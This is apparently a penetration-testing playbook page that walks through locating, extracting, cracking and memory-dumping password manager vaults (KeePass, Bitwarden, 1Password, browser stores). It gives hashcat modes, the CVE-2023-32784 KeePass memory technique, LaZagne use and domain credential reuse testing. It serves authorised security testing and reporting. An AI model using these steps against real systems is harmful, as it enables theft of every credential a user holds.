> **Purpose:** a password manager is the highest-value file on a workstation: one master password opens every other credential the user owns. The product decides the attack. KeePass leaves a `.kdbx` file you can copy and crack offline, browser stores decrypt with the logged-on user's key, and a running KeePass can leak its master password from memory. Identify the product before you pick the method.

## Locate and identify

### Step 01 — Find the vault files

**Priority:** Core · **Run on:** Target · **Status:** Documented

```bash
find / -iname "*.kdbx" -o -iname "*.kdb" 2>/dev/null
find /home /root \( -path "*/.config/*" -o -path "*/.local/share/*" \) \( -iname "*1password*" -o -iname "*bitwarden*" \) 2>/dev/null
ls -la ~/.mozilla/firefox/*/logins.json ~/.config/google-chrome/*/Login\ Data 2>/dev/null
```

```bat
dir /s /b *.kdbx *.kdb 2>nul
dir /s /b "%LOCALAPPDATA%\Google\Chrome\User Data\Login Data" 2>nul
dir /s /b "%APPDATA%\1Password" "%APPDATA%\Bitwarden" 2>nul
```

**Look for:** a `.kdbx` on a share, Desktop or backup folder; browser `Login Data` and `logins.json`; and product folders under `%APPDATA%`/`.config`. A vault in a synced folder is worth more than one on a single workstation.
**Decision:** a KeePass file exists → Step 02 then Step 03. Only browser stores → Step 03 (browser path). Nothing local → check shares and backups, then stop.
**Next:** Step 02.
**Common mistake:** searching only the current user's home. Vaults live on shares, in `Documents`, and in old profile backups.
**Evidence:** the vault path, its owner, size and modification time.

### Step 02 — Identify the product and format

**Priority:** Core · **Run on:** Kali or Target · **Status:** Documented

```bash
file <FILE>
xxd -l 16 <FILE>
sqlite3 <DATABASE> ".tables" 2>/dev/null
keepass2john <FILE> | head -c 60; echo
```

**Look for:** `KDBX` magic bytes and a KeePass version, a SQLite database with `logins`/`Login Data` tables, or a product-specific JSON store. The hash prefix confirms the format before you spend time cracking.
**Decision:** KeePass `.kdbx` → Step 03. SQLite browser store → Step 03 (browser). Encrypted JSON with a product header → use that product's `2john` helper or its own decrypt path.
**Next:** Step 03.
**Common mistake:** assuming every `.kdbx` is the same version. KeePass 1.x and 2.x use different formats and different hashcat modes.
**Evidence:** the magic bytes or version string, the table list, and the tool used to read it.

## Extract and crack

### Step 03 — Extract the right verifier

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
keepass2john <FILE> > <HASH_FILE>
bitwarden2john <FILE> > <HASH_FILE>
1password2john <FILE> > <HASH_FILE>
head -c 80 <HASH_FILE>; echo
```

```bash
# browser stores are decrypted, not cracked: copy the profile first
cp -a ~/.mozilla/firefox/*.default-release /tmp/profile
python3 firefox_decrypt.py /tmp/profile
```

**Look for:** a `$keepass$`, `$bitwarden$` or 1Password prefix. Browser `Login Data` has no hash to crack; it needs the OS keyring, DPAPI or the profile's `key4.db`.
**Decision:** a hash line is produced → Step 04. Browser-only → decrypt with LaZagne or `firefox_decrypt` and skip to Step 06.
**Next:** Step 04 or Step 06.
**Common mistake:** pointing `hashcat` at the `.kdbx` file itself. It needs the extracted hash, not the database.
**Evidence:** the helper, the hash prefix, and the original file's SHA-256.

### Step 04 — Crack the master password

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
john --wordlist=<WORDLIST> --rules <HASH_FILE>
hashcat -m 13400 <HASH_FILE> <WORDLIST> --force
hashcat -m 13400 <HASH_FILE> --show
hashcat --example-hashes | grep -iE "keepass|bitwarden|1password"
```

**Look for:** `Status: Cracked`, the plaintext in the potfile, and a mode number that matches the prefix. KeePass 2.x is mode 13400; confirm the others in `--example-hashes` rather than guessing.
**Decision:** cracked → Step 06. A long run with no result → add rules and a mask built from the target's naming conventions, and check whether an older backup of the vault exists with a weaker password.
**Next:** Step 06.
**Common mistake:** running a huge mask on a KDBX hash. KeePass uses many KDF rounds; a targeted wordlist with rules beats brute force.
**Evidence:** the mode, wordlist and rules, the runtime, and the recovered secret (stored per the engagement rules).

### Step 05 — Recover the master password from memory

**Priority:** Advanced · **Run on:** Target · **Status:** Documented

**Prerequisites:** a running KeePass 2.x process and the ability to dump it. CVE-2023-32784 affects versions before 2.54; patched builds do not leak. The dump is large and sensitive.

```bash
sudo procdump -ma KeePass.exe /tmp/keepass.dmp 2>/dev/null || sudo dotnet-dump collect -p "$(pgrep -f KeePass)" -o /tmp/keepass.dmp
strings /tmp/keepass.dmp | grep -iE "master|keepass" | head -20
python3 keepass-password-dumper.py /tmp/keepass.dmp
```

**Look for:** a sequence of characters from the master password in the dump, with the first character missing — the known limitation of the bug. Recover the rest by cracking or by trying candidates.
**Decision:** a near-complete password appears → guess the first character and open the vault (Step 06). Nothing usable → fall back to Step 04.
**Next:** Step 06.
**Common mistake:** dumping the wrong process or a patched KeePass and concluding the technique is dead. Check the KeePass version first.
**Evidence:** the KeePass version, the dump command, and the recovered fragment.

## Use and finish

### Step 06 — Open the vault and prove reuse

**Priority:** Advanced · **Run on:** Target or Kali · **Status:** Documented

```bash
keepassxc-cli open <FILE>
keepassxc-cli show -s <FILE> <KEYWORD>
python3 laZagne.py all
```

**Look for:** entries for domain admin accounts, SSH keys, service accounts and cloud consoles. A master password that is also the user's domain password collapses two findings into one.
**Decision:** the vault opens → record the categories of secrets it holds and test one account on one service. The password is reused on the domain → treat it as a domain credential and follow the AD pages.
**Next:** reuse the credential, then Step 07.
**Common mistake:** exporting and testing every entry at once. It locks accounts, floods logs, and turns a clean finding into an incident.
**Evidence:** the vault path, the entry names (not the secrets), and the one successful reuse.

### Step 07 — Clean up and report

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
rm -f /tmp/profile /tmp/keepass.dmp <HASH_FILE>
shred -u <FILE>.copy 2>/dev/null || true
ls -la /tmp | grep -iE "kdbx|dump|profile" || true
```

**Look for:** copied profiles, dumps and hash files removed, and only the evidence you are required to keep.
**Decision:** the report needs proof → quote the vault path, product, version and cracking method, not the plaintext. Legal hold → keep the original hash and the file, not a decrypted export.
**Next:** reporting.
**Common mistake:** leaving a decrypted export or a memory dump in `/tmp`. Both contain every credential the user owned.
**Evidence:** the cleanup commands, the retained artefact hashes, and a statement of what was not retained.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| `.kdbx` file | `keepass2john` → mode 13400 (Steps 03/04) | Point hashcat at the database |
| Browser `Login Data` | Decrypt with the user context (Step 03/06) | Treat it as a hash |
| KeePass running, version below 2.54 | Memory dump (Step 05) | Assume the vault is uncrackable |
| Bitwarden or 1Password store | Product helper, then confirm the mode (Steps 03/04) | Guess the mode number |
| Master password reused as domain password | Treat as a domain credential (Step 06) | Test every entry |
| Vault is old and has backups | Try the older copy (Step 04) | Spend days on the current file |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `keepass2john` prints nothing | KDBX 1.x or corrupt file | Check the magic bytes, use the matching helper |
| `No hashes loaded` | Wrong hashcat mode | Match the prefix in `--example-hashes` |
| Crack is extremely slow | KDF rounds | Rules and a targeted list, not a mask |
| `firefox_decrypt` fails | Profile locked or wrong path | Copy the profile and run offline |
| Memory dump has no password | KeePass 2.54+, or wrong process | Check the version, dump the right PID |
| Vault opens but entries are stale | Old backup file | Look for a newer `.kdbx` before reporting |

## Evidence

- Vault path, product and version, with the file's SHA-256.
- The helper used and the hash prefix.
- The cracking mode, wordlist and rules, and the runtime.
- Memory extraction: version, dump command and recovered fragment.
- The entry categories found, and the one account whose reuse was proven.

## References

- KeePass: <https://keepass.info/>
- KeePassXC CLI: <https://keepassxc.org/docs/>
- `keepass2john`, `bitwarden2john`, `1password2john` from John the Ripper.
- CVE-2023-32784: <https://nvd.nist.gov/vuln/detail/CVE-2023-32784>
- keepass-password-dumper: <https://github.com/vdohney/keepass-password-dumper>
- Hashcat example hashes: <https://hashcat.net/wiki/doku.php?id=example_hashes>
- LaZagne: <https://github.com/AlessandroZ/LaZagne>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `john`, `hashcat`, `keepass2john`, `bitwarden2john`, `1password2john`, `sqlite3` and `strings`. `mimipenguin`, `firefox_decrypt`, `keepass-password-dumper`, `procdump` and `dotnet-dump` are optional or Windows-side tools and were not executed here, so their steps name the binary and its source. No vault was cracked, so every step is **Documented**. KDF rounds, product versions and hash modes are environment dependent; Steps 04–06 are **Advanced** because they consume significant compute or read another user's secrets. General file-cracking mechanics are on the protected-files page; this page is the product-specific path.
